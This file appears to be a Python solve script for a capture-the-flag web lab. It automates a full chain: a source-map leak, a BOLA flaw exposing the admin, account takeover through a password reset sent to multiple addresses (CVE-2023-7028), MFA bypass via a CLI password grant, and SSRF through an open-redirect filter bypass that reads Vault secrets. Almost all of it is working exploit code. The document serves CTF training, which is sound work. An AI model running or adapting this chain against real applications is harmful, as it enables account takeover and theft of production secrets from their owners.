#!/usr/bin/env python3
"""Atlas Ops: source map -> BOLA on /api/v1 -> reset to [admin, me] (CVE-2023-7028) -> MFA bypass via the
atlas-cli password grant -> webhook-tester SSRF through an open redirect (/\\) -> Vault (X-Vault-Request).
usage: python3 solve.py <instance-link>      (pip install requests)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import json, re, secrets
import gate, instance


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    base = instance.web_lab(sys.argv[1])
    print(f"[*] lab: {base}")
    s = gate.session(base)
    print("[+] proof-of-work gate passed")

    me = f"tester{secrets.token_hex(3)}@example.ctf"
    r = s.post(f"{base}/auth/register", data={"name": "Tess Ter", "company": "Tester Co", "email": me, "password": "Passw0rd!x"}, timeout=15)
    assert "/dashboard" in r.url, r.url
    print(f"[0] registered {me}")

    # 1. source map -> hidden API inventory
    js = s.get(f"{base}/static/js/app.min.js", timeout=15).text
    smap = s.get(f"{base}/static/js/" + re.search(r"sourceMappingURL=(\S+)", js).group(1), timeout=15).json()
    src = "\n".join(smap["sourcesContent"])
    staff = int(re.search(r"STAFF_WORKSPACE_ID = (\d+)", src).group(1))
    print(f"[1] source map {smap['sources']}: /api/v1 members, atlas-cli grant, staff workspace #{staff}")

    # 2. BOLA: v2 checks the workspace, the deprecated v1 does not
    assert s.get(f"{base}/api/v2/workspaces/{staff}/members", timeout=15).status_code == 403
    admin = next(m for m in s.get(f"{base}/api/v1/workspaces/{staff}/members", timeout=15).json()["members"] if m["role"] == "admin")
    print(f"[2] v2 -> 403, v1 leaks the admin: {admin['email']} (mfa={admin['mfa_enabled']})")

    # 3. password reset to [admin, me]: account found by the first address, link mailed to every address
    s.post(f"{base}/api/v2/auth/password-reset", json={"email": [admin["email"], me]}, timeout=15)
    body = next(m["body"] for m in s.get(f"{base}/api/v2/inbox", timeout=15).json()["messages"] if admin["email"] in m["body"])
    newpw = "Pwn3d-" + secrets.token_hex(6)
    s.post(f"{base}/auth/reset", data={"token": re.search(r"token=([0-9a-f]+)", body).group(1), "password": newpw}, timeout=15)
    print("[3] the admin's reset link landed in my inbox; admin password changed")

    # 4. web login stops at /auth/mfa, the CLI password grant does not check MFA
    s.cookies.pop("atlas.sid", None)
    r = s.post(f"{base}/auth/login", data={"email": admin["email"], "password": newpw}, timeout=15)
    assert "/auth/mfa" in r.url, r.url
    tok = s.post(f"{base}/api/v2/auth/token", json={"grant_type": "password", "client_id": "atlas-cli",
                                                     "username": admin["email"], "password": newpw}, timeout=15).json()["access_token"]
    B = {"Authorization": "Bearer " + tok}
    print("[4] web login wants TOTP; POST /api/v2/auth/token (atlas-cli) returned a bearer token")

    # 5. admin settings name Vault; the webhook tester checks only the first URL and follows redirects
    cfg = s.get(f"{base}/api/v2/admin/settings", headers=B, timeout=15).json()
    api, vault = cfg["internal_api"], cfg["secrets_backend"]["address"]
    test = f"{base}/api/v2/admin/integrations/test"
    print(f"[5] settings: vault={vault}, internal_api={api}; direct -> {s.post(test, json={'url': vault + '/v1/sys/health'}, headers=B, timeout=30).json().get('error')}")
    hop = f"{api}/auth/continue?next=/\\{vault.split('://')[1]}/v1/secret/data/atlas/prod"   # "/\" passes the "//" filter
    first = s.post(test, json={"url": hop, "method": "GET"}, headers=B, timeout=30).json()
    print(f"[6] via the open redirect without the header: HTTP {first.get('status')} {first.get('response', '')[:60]}")
    out = s.post(test, json={"url": hop, "method": "GET", "headers": {"X-Vault-Request": "true"}}, headers=B, timeout=30).json()
    flag = json.loads(out["response"])["data"]["data"]["deploy_key"]
    print(f"[7] with X-Vault-Request: {out['final_url']}\n[+] flag: {flag}")


if __name__ == "__main__":
    main()
